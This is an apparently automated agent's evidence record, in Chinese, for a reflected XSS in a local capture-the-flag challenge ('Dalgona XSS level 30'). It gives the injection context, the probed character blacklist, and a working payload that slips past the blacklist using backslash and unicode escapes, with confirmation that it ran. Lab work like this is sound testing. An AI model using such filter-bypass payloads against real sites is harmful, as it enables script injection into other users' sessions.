# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"目标 http://127.0.0.1:33000/page?name= (Dalgona XSS level 30 \"Umbrella\") 存在反射型 XSS。\n上下文：`\u003cdiv class=\"solution-text\"\u003e\u003cscript\u003e var name = \"%s\"; document.write('Hello ' + name); \u003c/script\u003e\u003c/div\u003e`，服务端仅做 msg.replace('\"','\\\\\"')，黑名单为 `\u003c\u003e'` + A-Z + `[]`（逐字符探测确认：BLOCKED `\u003c\u003eABCDEFGHIJKLMNOPQRSTUVWXYZ[]`）。\n绕过：payload `\\\";alert(\\u0053tring.from\\u0043har\\u0043ode(88,83,83))//`，服务端把 `\"` 变 `\\\"`，与输入自带的反斜杠组成 `\\\\\"`，闭合 JS 字符串并执行；大写字母用 ES5 标识符 unicode 转义 `\\u0053`/`\\u0043` 规避黑名单，`fromCharCode(88,83,83)` 生成 \"XSS\"。\n观测：响应回显 `var name = \"\\\\\";alert(\\u0053tring.from\\u0043har\\u0043ode(88,83,83))//\"; document.write('Hello ' + name);`；在容器内用 app 自带 check.js 执行该页面（QT_QPA_PLATFORM=phantom）stdout 输出 `XSS`，证明 alert('XSS') 实际执行。","evidence_id":"xben087-page-name-reflected-xss","identifier":"save_xss_payload_evidence","tool_name":"do_http_request"}
```

